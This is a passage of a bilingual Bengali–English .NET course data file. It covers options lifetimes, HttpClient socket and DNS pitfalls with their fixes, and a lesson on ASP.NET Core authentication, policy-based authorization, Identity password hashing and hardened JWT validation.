              en: "Resilience pipelines like Polly's `AddStandardResilienceHandler()` plug into this exact `DelegatingHandler` chain.",
            },
          ],
        },
      ],
      symbolWarning: {
        title: {
          bn: "Options লাইফটাইম ও HttpClient প্যাটার্ন কুইক চিটশিট",
          en: "Options Lifetimes & HttpClient Patterns Cheat Sheet",
        },
        items: [
          {
            symbol: "IOptions<T>",
            context: { bn: "Singleton — নো রিলোড", en: "Singleton — static" },
            meaning: {
              bn: "স্টার্টআপে একবার কনফিগারেশন পড়ে; সবচেয়ে ফাস্ট, কিন্তু ফাইলে পরিবর্তন ধরবে না।",
              en: "Read once on startup; zero per-request overhead, does not reload on config file changes.",
            },
          },
          {
            symbol: "IOptionsSnapshot<T>",
            context: { bn: "Scoped — প্রতি রিকোয়েস্ট", en: "Scoped — per request" },
            meaning: {
              bn: "প্রতিটি HTTP রিকোয়েস্টে একবার নতুন মান পড়ে (একই রিকোয়েস্টের ভেতর কনসিস্টেন্ট থাকে)। Singleton-এ ব্যবহার নিষিদ্ধ।",
              en: "Recomputes once per HTTP scope for consistent per-request reloads; cannot be injected into Singletons.",
            },
          },
          {
            symbol: "IOptionsMonitor<T>",
            context: { bn: "Singleton — লাইভ রিলোড", en: "Singleton — live reload" },
            meaning: {
              bn: "Singleton বা `BackgroundService`-এ `.CurrentValue` ও `OnChange()` দিয়ে লাইভ কনফিগারেশন পড়ে।",
              en: "Safe inside Singletons and workers; always returns fresh `.CurrentValue` and fires `OnChange` callbacks.",
            },
          },
          {
            symbol: "AddHttpClient<T>()",
            context: { bn: "Typed Client (IHttpClientFactory)", en: "Typed Client (IHttpClientFactory)" },
            meaning: {
              bn: "সকেট পুলিং ও ২-মিনিটের হ্যান্ডলার রোটেশন করে — `TIME_WAIT` ও স্টেল DNS দুটি সমস্যাই দূর করে।",
              en: "Pools TCP connections while rotating handlers to prevent both socket exhaustion and stale DNS.",
            },
          },
        ],
      },
      expressionInspector: [
        {
          expr: "ExchangeRate__ApiKey",
          type: "Environment Variable",
          value: "Maps to ExchangeRate:ApiKey",
          explanation: {
            bn: "ডাবল আন্ডারস্কোর (`__`) সব অপারেটিং সিস্টেমে (Windows/Linux/Docker) নেস্টেড JSON কী (`:`) হিসেবে অনুবাদ হয়।",
            en: "Double underscore (`__`) is the cross-platform environment variable separator for hierarchical config sections.",
          },
        },
        {
          expr: ".ValidateDataAnnotations().ValidateOnStart()",
          type: "OptionsBuilder<T>",
          value: "Fails host startup on invalid config",
          explanation: {
            bn: "`[Required]`, `[Range]`, `[Url]` অ্যাট্রিবিউটগুলো স্টার্টআপেই যাচাই করে নেয়।",
            en: "Runs DataAnnotations validation during startup instead of letting bad config reach production traffic.",
          },
        },
        {
          expr: "SocketsHttpHandler { PooledConnectionLifetime = TimeSpan.FromMinutes(2) }",
          type: "HttpMessageHandler",
          value: "Alternative to IHttpClientFactory for long-lived singletons",
          explanation: {
            bn: "DI ছাড়া কনসোল অ্যাপে Singleton `HttpClient` রাখতেই হলে `PooledConnectionLifetime` সেট করলে DNS আপডেট কাজ করে!",
            en: "In standalone apps without DI, a static `HttpClient` with `SocketsHttpHandler.PooledConnectionLifetime` set is Microsoft's recommended alternative.",
          },
        },
        {
          expr: "builder.Services.AddTransient<ApiKeyHeaderHandler>()",
          type: "IServiceCollection",
          value: "Required lifetime for DelegatingHandler",
          explanation: {
            bn: "প্রতিটি হ্যান্ডলার চেইনের জন্য নতুন ইনস্ট্যান্স দরকার, তাই `DelegatingHandler` সবসময় Transient হবে।",
            en: "`IHttpClientFactory` wires each handler's `InnerHandler`, so `DelegatingHandler` must always be Transient.",
          },
        },
      ],
      walkthroughTitle: {
        bn: "Configuration ও `HttpClient`-এর ৩টি ভয়ংকর প্রোডাকশন ফাঁদ",
        en: "3 Dangerous Configuration & `HttpClient` Production Traps",
      },
      traps: [
        {
          title: {
            bn: "Trap 1: প্রতি রিকোয়েস্টে `using var client = new HttpClient()` -> TCP `TIME_WAIT` Exhaustion",
            en: "Trap 1: Per-Request `using var client = new HttpClient()` Causes Socket Exhaustion",
          },
          severity: "perf",
          lang: "csharp",
          incorrectCode: `// BUG: Creates a new socket pool on every request and strands sockets in TIME_WAIT!
app.MapGet("/price/{sku}", async (string sku) =>
{
    using var client = new HttpClient();
    return await client.GetStringAsync($"https://pricing.internal/api/{sku}");
});`,
          errorOutput: `System.Net.Http.HttpRequestException: Only one usage of each socket address (protocol/network address/port) is normally permitted. (pricing.internal:443)
 ---> System.Net.Sockets.SocketException (10048)`,
          correctCode: `// FIX: Inject a Typed Client registered with builder.Services.AddHttpClient<PricingClient>()
app.MapGet("/price/{sku}", async (string sku, PricingClient pricing, CancellationToken ct) =>
    await pricing.GetPriceAsync(sku, ct));`,
          explanation: {
            bn: "হট পাথে `new HttpClient()` ডিসপোজ করলে OS কার্নেল সকেটগুলোকে `TIME_WAIT`-এ আটকে রাখে। `AddHttpClient<PricingClient>()` ব্যবহার করলে TCP কানেকশন পুল রিইউজ হয় এবং DNS-ও রোটেট হয়।",
            en: "Injecting a factory-managed Typed Client reuses pooled sockets across thousands of requests per second while safely rotating handlers for DNS freshness.",
          },
        },
        {
          title: {
            bn: "Trap 2: Singleton সার্ভিসে `IOptionsSnapshot<T>` ইনজেক্ট করে Captive Dependency ক্র্যাশ",
            en: "Trap 2: Injecting Scoped `IOptionsSnapshot<T>` Into a Singleton Service",
          },
          severity: "crash",
          lang: "csharp",
          incorrectCode: `// Registered as Singleton: builder.Services.AddSingleton<SyncWorker>();
public sealed class SyncWorker(IOptionsSnapshot<ExchangeRateOptions> snapshot)
{
    public string Url => snapshot.Value.BaseUrl;
}`,
          errorOutput: `System.InvalidOperationException: Cannot consume scoped service 'Microsoft.Extensions.Options.IOptionsSnapshot\`1[ExchangeRateOptions]' from singleton 'SyncWorker'.`,
          correctCode: `// FIX: Use IOptionsMonitor<T> (Singleton) inside Singleton services!
public sealed class SyncWorker(IOptionsMonitor<ExchangeRateOptions> monitor)
{
    public string Url => monitor.CurrentValue.BaseUrl;
}`,
          explanation: {
            bn: "`IOptionsSnapshot<T>` হলো **Scoped**, তাই এটি Singleton-এর ভেতর ঢোকালে ASP.NET Core-এর DI ভ্যালিডেটর স্টার্টআপেই ক্র্যাশ করায়। Singleton-এ সবসময় `IOptionsMonitor<T>` (অথবা রিলোড না লাগলে `IOptions<T>`) ব্যবহার করো।",
            en: "`IOptionsSnapshot<T>` has Scoped lifetime and cannot be captured by a Singleton. Switch to `IOptionsMonitor<T>` for live-reloading singletons.",
          },
        },
        {
          title: {
            bn: "Trap 3: Singleton সার্ভিসের ভেতরে Typed `HttpClient` ক্যাপচার করে DNS রোটেশন অকেজো করা",
            en: "Trap 3: Capturing a Typed `HttpClient` Inside a Singleton Breaks DNS Rotation",
          },
          severity: "perf",
          lang: "csharp",
          incorrectCode: `// BUG: Typed clients are Transient, so injecting ExchangeRateClient into a Singleton
// traps ONE HttpClient forever — defeating IHttpClientFactory's 2-minute handler rotation!
builder.Services.AddHttpClient<ExchangeRateClient>();
builder.Services.AddSingleton<RateCacheService>(); // Takes ExchangeRateClient in ctor!`,
          errorOutput: `Warning: After upstream blue-green IP swap, RateCacheService keeps sending requests to the old IP and timing out.`,
          correctCode: `// FIX Option A: Inject IHttpClientFactory in the Singleton and call CreateClient() per operation.
// FIX Option B: Configure SocketsHttpHandler.PooledConnectionLifetime on a long-lived client:
builder.Services.AddHttpClient<ExchangeRateClient>()
    .ConfigurePrimaryHttpMessageHandler(() => new SocketsHttpHandler
    {
        PooledConnectionLifetime = TimeSpan.FromMinutes(2)
    })
    .SetHandlerLifetime(Timeout.InfiniteTimeSpan);`,
          explanation: {
            bn: "কোনো Singleton সার্ভিসের কনস্ট্রাক্টরে Typed Client ইনজেক্ট করলে সেই একটিই `HttpClient` চিরকাল থেকে যায় — ফলে ফ্যাক্টরি আর নতুন হ্যান্ডলার দিতে পারে না! Singleton-এ `IHttpClientFactory` ইনজেক্ট করো অথবা `SocketsHttpHandler.PooledConnectionLifetime` সেট করো।",
            en: "Injecting a Transient Typed Client into a Singleton pins one `HttpMessageHandler` forever. Either inject `IHttpClientFactory` or configure `SocketsHttpHandler.PooledConnectionLifetime` with `Timeout.InfiniteTimeSpan` handler lifetime.",
          },
        },
      ],
      advancedDive: {
        heading: {
          bn: "সোর্স-জেনারেটেড Options Validation এবং `SocketsHttpHandler` বনাম `IHttpClientFactory`",
          en: "Compile-Time Options Validation & `SocketsHttpHandler` Internals",
        },
        intro: {
          bn: ".NET 8/9-এ রিফ্লেকশন ছাড়াই Options ভ্যালিডেশন করা যায় এবং `SocketsHttpHandler` বুঝলে হাই-স্কেল নেটওয়ার্কিং আরও স্পষ্ট হয়।",
          en: ".NET 8+ introduced source-generated options validation and clarified when `SocketsHttpHandler` beats handler rotation.",
        },
        blocks: [
          {
            title: {
              bn: "১. `[OptionsValidator]` দিয়ে জিরো-রিফ্লেকশন Options ভ্যালিডেশন (.NET 8+)",
              en: "1. Zero-Reflection `[OptionsValidator]` Source Generator (.NET 8+)",
            },
            body: {
              bn: "স্ট্যান্ডার্ড `ValidateDataAnnotations()` রানটাইমে রিফ্লেকশন ব্যবহার করে। `[OptionsValidator]` অ্যাট্রিবিউট দিলে কম্পাইলার নিজেই দ্রুত, AOT-বান্ধব ভ্যালিডেশন কোড তৈরি করে দেয়!",
              en: "Decorating a partial `IValidateOptions<T>` class with `[OptionsValidator]` generates reflection-free validation code at compile time.",
            },
            lang: "csharp",
            code: `using Microsoft.Extensions.Options;

[OptionsValidator]
public sealed partial class ValidateExchangeRateOptions
    : IValidateOptions<ExchangeRateOptions>
{
}

// Register in Program.cs:
builder.Services.AddSingleton<IValidateOptions<ExchangeRateOptions>, ValidateExchangeRateOptions>();`,
          },
          {
            title: {
              bn: "২. `PooledConnectionLifetime` বনাম `SetHandlerLifetime`",
              en: "2. `PooledConnectionLifetime` vs. `SetHandlerLifetime`",
            },
            body: {
              bn: "অফিশিয়াল Microsoft গাইডলাইন অনুযায়ী: `IHttpClientFactory` সেরা যখন তোমার একাধিক ডাউনস্ট্রিম সার্ভিসের জন্য `DelegatingHandler`, লগিং, ও Polly রেজিলিয়েন্স চেইন দরকার। আর যদি কোনো Singleton ক্লাসে একটি `HttpClient` চিরকাল ধরে রাখতেই হয়, তবে `SocketsHttpHandler { PooledConnectionLifetime = TimeSpan.FromMinutes(2) }` সেট করলে কানেকশন লেভেলেই DNS রিফ্রেশ হয়ে যায়!",
              en: "Use `IHttpClientFactory` for DI-managed Typed Clients, `DelegatingHandler` pipelines, and Polly resilience. If you must keep a long-lived singleton `HttpClient`, configure `SocketsHttpHandler.PooledConnectionLifetime` so DNS refreshes cleanly at the connection pool layer.",
            },
          },
        ],
        checklist: [
          {
            bn: "সব কনফিগারেশন সেকশন স্ট্রংলি-টাইপড Options ক্লাসে বাইন্ড করে `.ValidateOnStart()` দাও।",
            en: "Bind every config section to a strongly-typed Options class with `.ValidateOnStart()`.",
          },
          {
            bn: "ডেভ সিক্রেট `dotnet user-secrets`-এ এবং প্রোডাকশন সিক্রেট Env Vars / Key Vault-এ রাখো।",
            en: "Store local secrets in `dotnet user-secrets` and production secrets in Environment Variables or a secret vault.",
          },
          {
            bn: "কখনোই রিকোয়েস্ট হ্যান্ডলারে `using var client = new HttpClient()` লিখো না।",
            en: "Never instantiate `using var client = new HttpClient()` inside a request handler or loop.",
          },
          {
            bn: "Singleton সার্ভিসে কখনোই `IOptionsSnapshot<T>` বা সাধারণ Transient Typed Client ক্যাপচার করো না।",
            en: "Never capture `IOptionsSnapshot<T>` or a rotating Transient Typed Client inside a Singleton service.",
          },
        ],
      },
      practicePrompt: {
        title: {
          bn: "মিনি চ্যালেঞ্জ: `SmsGatewayOptions` + Typed `SmsClient` সেটআপ করো",
          en: "Mini Challenge: Wire `SmsGatewayOptions` + a Typed `SmsClient`",
        },
        prompt: {
          bn: "`SmsGatewayOptions` (`EndpointUrl` [Required, Url], `SenderId` [Required], `TimeoutSeconds` [Range(1, 15)]) তৈরি করে `.ValidateDataAnnotations().ValidateOnStart()` দিয়ে রেজিস্টার করো, এবং `AddHttpClient<SmsClient>` দিয়ে `BaseAddress` ও `Timeout` সেট করে একটি `SendAsync(string phone, string text, CancellationToken ct)` মেথড লেখো।",
          en: "Define `SmsGatewayOptions` (`EndpointUrl` [Required, Url], `SenderId` [Required], `TimeoutSeconds` [Range(1, 15)]), register it with `.ValidateDataAnnotations().ValidateOnStart()`, and configure a Typed `SmsClient` via `AddHttpClient<SmsClient>` exposing `SendAsync(string phone, string text, CancellationToken ct)`.",
        },
        hint: {
          bn: "`AddHttpClient<SmsClient>((sp, http) => { var opt = sp.GetRequiredService<IOptions<SmsGatewayOptions>>().Value; ... })` প্যাটার্নটি ব্যবহার করো।",
          en: "Use the service-provider overload of `AddHttpClient<SmsClient>((sp, http) => ...)` to read `IOptions<SmsGatewayOptions>`.",
        },
        lang: "csharp",
        sampleSolution: `using System.ComponentModel.DataAnnotations;
using System.Net.Http.Json;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Options;

public sealed class SmsGatewayOptions
{
    public const string SectionName = "SmsGateway";

    [Required, Url]
    public string EndpointUrl { get; set; } = string.Empty;

    [Required, StringLength(11, MinimumLength = 3)]
    public string SenderId { get; set; } = string.Empty;

    [Range(1, 15)]
    public int TimeoutSeconds { get; set; } = 5;
}

public sealed class SmsClient(HttpClient http, IOptions<SmsGatewayOptions> options)
{
    public async Task<bool> SendAsync(string phone, string text, CancellationToken ct)
    {
        var payload = new { from = options.Value.SenderId, to = phone, message = text };
        using var resp = await http.PostAsJsonAsync("v1/messages", payload, ct);
        return resp.IsSuccessStatusCode;
    }
}

public static class SmsServiceRegistration
{
    public static IServiceCollection AddSmsGateway(this IServiceCollection services)
    {
        services.AddOptions<SmsGatewayOptions>()
            .BindConfiguration(SmsGatewayOptions.SectionName)
            .ValidateDataAnnotations()
            .ValidateOnStart();

        services.AddHttpClient<SmsClient>((sp, http) =>
        {
            var opts = sp.GetRequiredService<IOptions<SmsGatewayOptions>>().Value;
            http.BaseAddress = new Uri(opts.EndpointUrl);
            http.Timeout = TimeSpan.FromSeconds(opts.TimeoutSeconds);
        }).SetHandlerLifetime(TimeSpan.FromMinutes(2));

        return services;
    }
}`,
      },
      nextBridge: {
        text: {
          bn: "এখন তোমার API কনফিগারেশন নিরাপদে লোড করে এবং সকেট ফুরানো ছাড়াই ডাউনস্ট্রিম সার্ভিসে কল করতে পারে। **কিন্তু যে কেউ কি তোমার `POST /api/v1/books` এন্ডপয়েন্ট কল করে ডেটা পাল্টে দিতে পারবে?** চলো পরের অধ্যায়ে শিখি Authentication বনাম Authorization, Claims ও Policies, Identity Password Hashing, এবং নিরাপদ JWT Bearer + Rotating HttpOnly Refresh Token আর্কিটেকচার!",
          en: "Your API now loads validated config safely and calls upstream services without socket exhaustion. **Next question: who is allowed to call your endpoints, and how do you prove their identity securely?** Up next: Authentication vs. Authorization, Claims & Policies, Identity password hashing, and production JWT Bearer + HttpOnly Refresh Tokens!",
        },
        nextSlug: "dotnet-auth-identity-jwt",
        nextTitle: {
          bn: "Authentication, Authorization, Identity ও JWT Security",
          en: "Authentication, Authorization, Identity & JWT Security",
        },
      },
    },
  },

  // =========================================================================
  // LESSON 21: Authentication, Policy-Based Authorization, Identity & JWT Security
  // =========================================================================
  {
    slug: "dotnet-auth-identity-jwt",
    stageId: 1,
    order: 21,
    csharpCurriculumTier: 3,
    codeMode: "csharp-only",
    title: {
      bn: "Authentication, Policy-Based Authorization, Identity Hashing ও JWT Security",
      en: "Authentication, Policy-Based Authorization, Identity Hashing & JWT Security",
    },
    shortTitle: {
      bn: "Auth, Identity & JWT",
      en: "Auth, Identity & JWT",
    },
    summary: {
      bn: "**Authentication** ('তুমি কে?') বনাম **Authorization** ('তুমি কী করতে পারবে?'), **Claims & Policy-based Authorization** (`AddPolicy`, কাস্টম `IAuthorizationRequirement`), **ASP.NET Core Identity Password Hashing (PBKDF2 + Salt)**, **JWT Bearer Validation** (`TokenValidationParameters`, স্বল্পমেয়াদী Access Token + Rotating `HttpOnly` Refresh Token), এবং মারাত্মক সিকিউরিটি ফাঁদ (`alg: none`, `localStorage` বনাম `HttpOnly` কুকি, `UseAuthentication()` ক্রম) গভীরভাবে শেখো।",
      en: "Master Authentication ('Who are you?') vs. Authorization ('What can you do?'), Claims & Policy-based Authorization (`AddPolicy`, custom `IAuthorizationRequirement`), ASP.NET Core Identity password hashing (salted PBKDF2), JWT Bearer validation (`TokenValidationParameters`, short-lived access + rotating `HttpOnly` refresh tokens), and critical security traps (`alg: none`, `localStorage` vs. `HttpOnly` cookies, middleware ordering).",
    },
    readMinutes: 20,
    difficulty: "Intermediate",
    prerequisites: ["dotnet-config-options-httpclient"],
    whyItMatters: {
      bn: "Broken Authentication আর Broken Access Control বছরের পর বছর **OWASP Top 10**-এর শীর্ষে আছে। একটিমাত্র ভুল — যেমন `UseAuthorization()`-এর পরে `UseAuthentication()` লেখা, `localStorage`-এ JWT রেখে XSS-এর হাতে তুলে দেওয়া, বা দুর্বল `TokenValidationParameters` — পুরো সিস্টেমের সব ইউজার ডেটা মুহূর্তেই হ্যাকারের হাতে তুলে দিতে পারে। ASP.NET Core-এর অথেনটিকেশন ও পলিসি সিস্টেম সঠিকভাবে জানলে তুমি প্রথম দিন থেকেই ডিফেন্স-ইন-ডেপথ এপিআই বানাতে পারবে।",
      en: "Broken Access Control and Authentication Failures sit at the top of the **OWASP Top 10** year after year. One mistake—misordering `UseAuthentication()`, storing tokens in `localStorage` where XSS steals them, or relaxing `TokenValidationParameters`—compromises every account in your system. Mastering ASP.NET Core's Claims, Policies, Identity hashing, and JWT architecture lets you build defense-in-depth APIs by default.",
    },
    mentalModel: {
      heading: {
        bn: "Authentication = পাসপোর্ট যাচাই ('তুমি কে?'), Authorization = বোর্ডিং পাস ও গেট নিয়ম ('তুমি কি লাউঞ্জে ঢুকতে পারবে?')",
        en: "Authentication Checks Your Passport ('Who Are You?'); Authorization Checks Your Permissions ('Can You Enter?')",
      },
      paragraphs: [
        {
          bn: "**Authentication (401 Unauthorized)** যাচাই করে রিকোয়েস্টকারী আসলে কে — এবং সফল হলে `HttpContext.User`-এ একটি **`ClaimsPrincipal`** বসিয়ে দেয় (যার ভেতরে `sub`, `email`, `role`, `department`-এর মতো **Claims** থাকে)। এরপর **Authorization (403 Forbidden)** সেই ক্লেইম ও কাস্টম রুল দেখে সিদ্ধান্ত নেয় এই ইউজার নির্দিষ্ট রিসোর্সটি অ্যাক্সেস করতে পারবে কি না! সাধারণ রোল চেকের (`[Authorize(Roles = \"Admin\")]`) চেয়ে **Policy-based Authorization** (`AddPolicy` + `IAuthorizationRequirement`) অনেক শক্তিশালী, কারণ এখানে বয়স, ডিপার্টমেন্ট, সাবস্ক্রিপশন টিয়ার বা রিসোর্সের মালিকানা — যেকোনো বিজনেস রুল এক জায়গায় পরিষ্কারভাবে লেখা যায়।",
          en: "**Authentication (401 Unauthorized)** proves identity and populates `HttpContext.User` with a **`ClaimsPrincipal`** carrying key-value **Claims** (`sub`, `email`, `role`, `department`). **Authorization (403 Forbidden)** then evaluates whether that identity is allowed to perform the requested action. Unlike brittle hard-coded role strings, **Policy-based Authorization** (`AddPolicy` + custom `IAuthorizationRequirement`) encapsulates complex business rules (subscription tier, tenure, resource ownership) cleanly and testably.",
        },
        {
          bn: "পাসওয়ার্ড কখনোই প্লেইনটেক্সটে বা সাধারণ SHA-256 দিয়ে হ্যাশ করে ডেটাবেসে রাখা যাবে না (GPU দিয়ে সেকেন্ডে বিলিয়ন SHA-256 হ্যাশ ভাঙা যায়!)। **ASP.NET Core Identity**-র `PasswordHasher<TUser>` প্রতি পাসওয়ার্ডের জন্য আলাদা ১২৮-বিট র‍্যান্ডম **Salt** তৈরি করে **PBKDF2-HMAC-SHA512** (600,000 ইটারেশন!) চালায় এবং কনস্ট্যান্ট-টাইম তুলনা করে — ফলে ডেটাবেস লিক হলেও রেইনবো টেবিল বা ব্রুট-ফোর্স প্রায় অসম্ভব হয়ে পড়ে।",
          en: "Never store plaintext passwords or fast hashes like MD5/SHA-256 (modern GPUs crack billions of SHA-256 hashes per second). **ASP.NET Core Identity's** `PasswordHasher<TUser>` generates a unique 128-bit cryptographic **salt** per user and runs **PBKDF2 with HMAC-SHA512** (600,000 iterations in .NET 8+ V3 format), plus constant-time verification and automatic `SuccessRehashNeeded` upgrades.",
        },
        {
          bn: "স্টেটলেস API-তে **JWT (JSON Web Token)** তিনটি Base64Url অংশ নিয়ে গঠিত: `Header.Payload.Signature`। সবচেয়ে জরুরি কথা: **JWT-এর Payload এনক্রিপ্টেড নয়, শুধু সাইন করা!** যে কেউ Base64 ডিকোড করে ক্লেইম পড়তে পারে, তাই এতে কখনো পাসওয়ার্ড বা সংবেদনশীল সিক্রেট রাখবে না। সার্ভার **`TokenValidationParameters`** দিয়ে সিগনেচার, `Issuer`, `Audience`, `Lifetime` ও অনুমোদিত অ্যালগরিদম (`HS256`/`RS256`) কঠোরভাবে যাচাই করে। প্রোডাকশন আর্কিটেকচারে **Access Token** থাকে খুব স্বল্পমেয়াদী (৫–১৫ মিনিট), আর **Refresh Token** রাখা হয় **`HttpOnly; Secure; SameSite=Strict`** কুকিতে এবং প্রতিবার ব্যবহারে রোটেট করা হয় (চুরি হলে টোকেন ফ্যামিলি রিভোক করতে)।",
          en: "A **JWT** has three Base64Url parts: `Header.Payload.Signature`. Crucial truth: **the payload is signed, NOT encrypted**—anyone can decode it, so never place secrets inside claims. On every request, `JwtBearer` validates signature, `Issuer`, `Audience`, `Lifetime`, and allowed algorithms via **`TokenValidationParameters`**. In production, keep **Access Tokens** short-lived (5–15 min) and pair them with **rotating Refresh Tokens** stored in **`HttpOnly; Secure; SameSite=Strict`** cookies with server-side hash storage and reuse detection.",
        },
      ],
      analogy: {
        bn: "Access Token হলো কনসার্টের ১৫ মিনিটের টেম্পোরারি রিস্টব্যান্ড যা গেটের গার্ড ডেটাবেস ছাড়াই সিগনেচার দেখে চিনতে পারে; আর `HttpOnly` কুকিতে থাকা Rotating Refresh Token হলো লকারের ভেতর রাখা সরকারি আইডি — যা দেখালে কাউন্টার নতুন রিস্টব্যান্ড দেয় এবং চুরি হয়েছে বুঝলে সাথে সাথে বাতিল করে!",
        en: "An Access Token is a 10-minute tamper-evident wristband verified locally at every door; a Rotating Refresh Token in an `HttpOnly` cookie is your vault-locked pass checked at the front desk to issue a fresh wristband—and revoked immediately if stolen.",
      },
    },
    predictPuzzle: {
      prompt: {
        bn: "আগে ভাবো: তোমার API-তে ভ্যালিড JWT টোকেন থাকা সত্ত্বেও `GET /api/v1/admin/reports` কল করলে **`403 Forbidden`** আসছে, কিন্তু `401 Unauthorized` নয়! এর অর্থ কী?",
        en: "Predict first: A caller sends a valid JWT to `GET /api/v1/admin/reports` and receives **`403 Forbidden`** instead of **`401 Unauthorized`**. What does that tell you?",
      },
      answer: {
        bn: "এর অর্থ **Authentication সফল হয়েছে** (সার্ভার চিনতে পেরেছে ইউজার কে — JWT সিগনেচার ও মেয়াদ ঠিক আছে!), কিন্তু **Authorization ব্যর্থ হয়েছে** (এই ইউজারের কাছে ওই এন্ডপয়েন্টের প্রয়োজনীয় Role, Claim বা Policy নেই)। `401` মানে 'তুমি কে চিনি না / টোকেন অবৈধ', আর `403` মানে 'তোমাকে চিনি, কিন্তু তোমার ঢোকার অনুমতি নেই'!",
        en: "**Authentication succeeded** (the JWT signature and expiration were valid, so ASP.NET Core knows who the user is), but **Authorization failed** (the user lacks the required Claim, Role, or Policy). `401` = unauthenticated; `403` = authenticated but not permitted.",
      },
    },
    visualizerId: "web-owasp",
    visualizerIntro: {
      bn: "নিচের Web Security / OWASP ভিজ্যুয়ালাইজারটি ঘুরে দেখো — বিশেষ করে XSS (`localStorage`-এ টোকেন চুরি) ও Access Control ফ্লোগুলো খেয়াল করো।",
      en: "Explore the Web Security / OWASP visualizer below, paying close attention to XSS token theft (`localStorage` vs. `HttpOnly` cookies) and Broken Access Control.",
    },
    codeExample: {
      title: {
        bn: "JWT Bearer Validation + Custom Policy (`IAuthorizationRequirement`) + Identity `PasswordHasher` + `HttpOnly` Refresh Cookie",
        en: "JWT Bearer Validation + Custom Policy (`IAuthorizationRequirement`) + Identity `PasswordHasher` + `HttpOnly` Refresh Cookie",
      },
      description: {
        bn: "কঠোর `TokenValidationParameters`, কাস্টম `MinimumTenureRequirement` পলিসি, `PasswordHasher<AppUser>`, এবং `HttpOnly; Secure; SameSite=Strict` রিফ্রেশ কুকি সেট করার সম্পূর্ণ .NET 8/9 উদাহরণ।",
        en: "A runnable .NET 8/9 security architecture combining strict `TokenValidationParameters`, a custom `IAuthorizationRequirement`, ASP.NET Core Identity's `PasswordHasher<T>`, and `HttpOnly` refresh cookies.",
      },
      c: {
        code: `// This lesson focuses on ASP.NET Core Authentication, Authorization, Identity & JWT.
#include <stdio.h>
int main(void) {
    printf("Open the C# tab for the runnable ASP.NET Core Auth & JWT example.\\n");
    return 0;
}`,
        note: {
          bn: "এই লেসনটি ASP.NET Core C#-কেন্দ্রিক (`csharp-only` মোডে C ট্যাব লুকানো থাকে)।",
          en: "This lesson is ASP.NET Core C#-focused (hidden in `csharp-only` mode).",
        },
        runCmd: "gcc note.c -o note && ./note",
      },
      rust: {
        code: `// This lesson focuses on ASP.NET Core Authentication, Authorization, Identity & JWT.
// Rust services typically combine argon2 for password hashing and jsonwebtoken with strict Validation.
fn main() {
    println!("Open the C# tab for the runnable ASP.NET Core Auth & JWT example.");
}`,
        note: {
          bn: "এই লেসনটি ASP.NET Core C#-কেন্দ্রিক (`csharp-only` মোডে Rust ট্যাব লুকানো থাকে)।",
          en: "This lesson is ASP.NET Core C#-focused (hidden in `csharp-only` mode).",
        },
        runCmd: "rustc note.rs && ./note",
      },
      csharp: {
        code: `using System.IdentityModel.Tokens.Jwt;
using System.Security.Claims;
using System.Security.Cryptography;
using System.Text;
using Microsoft.AspNetCore.Authentication.JwtBearer;
using Microsoft.AspNetCore.Authorization;
using Microsoft.AspNetCore.Identity;
using Microsoft.IdentityModel.Tokens;

var builder = WebApplication.CreateBuilder(args);

// 1. Load signing key from config/secrets (>= 256-bit key in production!)
string issuer = builder.Configuration["Jwt:Issuer"] ?? "https://auth.myshop.local";
string audience = builder.Configuration["Jwt:Audience"] ?? "myshop-api";
string signingSecret = builder.Configuration["Jwt:Key"]
    ?? "REPLACE_WITH_32_PLUS_BYTE_USER_SECRET_KEY_123456";
var signingKey = new SymmetricSecurityKey(Encoding.UTF8.GetBytes(signingSecret));

// 2. Strict JWT Bearer Authentication
builder.Services
    .AddAuthentication(JwtBearerDefaults.AuthenticationScheme)
    .AddJwtBearer(options =>
    {
        options.TokenValidationParameters = new TokenValidationParameters
        {
            ValidateIssuer = true,
            ValidIssuer = issuer,
            ValidateAudience = true,
            ValidAudience = audience,
            ValidateLifetime = true,
            ValidateIssuerSigningKey = true,
            IssuerSigningKey = signingKey,
            ValidAlgorithms = [SecurityAlgorithms.HmacSha256], // Blocks alg:none & algorithm confusion!
            ClockSkew = TimeSpan.FromSeconds(30)
        };
    });

// 3. Policy-Based Authorization with custom requirement
builder.Services.AddSingleton<IAuthorizationHandler, MinimumTenureHandler>();
builder.Services.AddAuthorizationBuilder()
    .AddPolicy("SeniorEngineer", policy => policy
        .RequireAuthenticatedUser()
        .RequireClaim("department", "Engineering")
        .AddRequirements(new MinimumTenureRequirement(2)));

builder.Services.AddSingleton<IPasswordHasher<AppUser>, PasswordHasher<AppUser>>();

var app = builder.Build();

// CRITICAL ORDER: Authentication MUST run BEFORE Authorization!
app.UseAuthentication();
app.UseAuthorization();

// Demo user with salted PBKDF2-HMAC-SHA512 hash
var hasher = app.Services.GetRequiredService<IPasswordHasher<AppUser>>();
var demoUser = new AppUser("u-101", "amina@myshop.local", "Engineering", 4);
string storedHash = hasher.HashPassword(demoUser, "Correct-Horse-Battery-99!");

app.MapPost("/api/v1/auth/login", (LoginRequest req, HttpContext http) =>
{
    var verify = hasher.VerifyHashedPassword(demoUser, storedHash, req.Password);
    if (req.Email != demoUser.Email || verify == PasswordVerificationResult.Failed)
        return TypedResults.Unauthorized();

    // Short-lived Access Token (10 minutes)
    var claims = new[]
    {
        new Claim(JwtRegisteredClaimNames.Sub, demoUser.Id),
        new Claim(JwtRegisteredClaimNames.Email, demoUser.Email),
        new Claim("department", demoUser.Department),
        new Claim("tenure_years", demoUser.TenureYears.ToString()),
    };

    var creds = new SigningCredentials(signingKey, SecurityAlgorithms.HmacSha256);
    var jwt = new JwtSecurityToken(
        issuer: issuer,
        audience: audience,
        claims: claims,
        expires: DateTime.UtcNow.AddMinutes(10),
        signingCredentials: creds);

    string accessToken = new JwtSecurityTokenHandler().WriteToken(jwt);

    // Opaque Refresh Token stored in HttpOnly + Secure + SameSite=Strict cookie (XSS-safe!)
    string refreshToken = Convert.ToBase64String(RandomNumberGenerator.GetBytes(32));
    http.Response.Cookies.Append("refresh_token", refreshToken, new CookieOptions
    {
        HttpOnly = true,
        Secure = true,
        SameSite = SameSiteMode.Strict,
        Path = "/api/v1/auth/refresh",
        Expires = DateTimeOffset.UtcNow.AddDays(7)
    });

    return TypedResults.Ok(new { accessToken, expiresInSeconds = 600 });
});

app.MapGet("/api/v1/engineering/secrets", (ClaimsPrincipal user) =>
    TypedResults.Ok(new
    {
        message = "Welcome, Senior Engineer!",
        userId = user.FindFirstValue(ClaimTypes.NameIdentifier)
    }))
    .RequireAuthorization("SeniorEngineer");

app.Run();

// --- Domain & Custom Authorization Requirement ---
public sealed record AppUser(string Id, string Email, string Department, int TenureYears);
public sealed record LoginRequest(string Email, string Password);

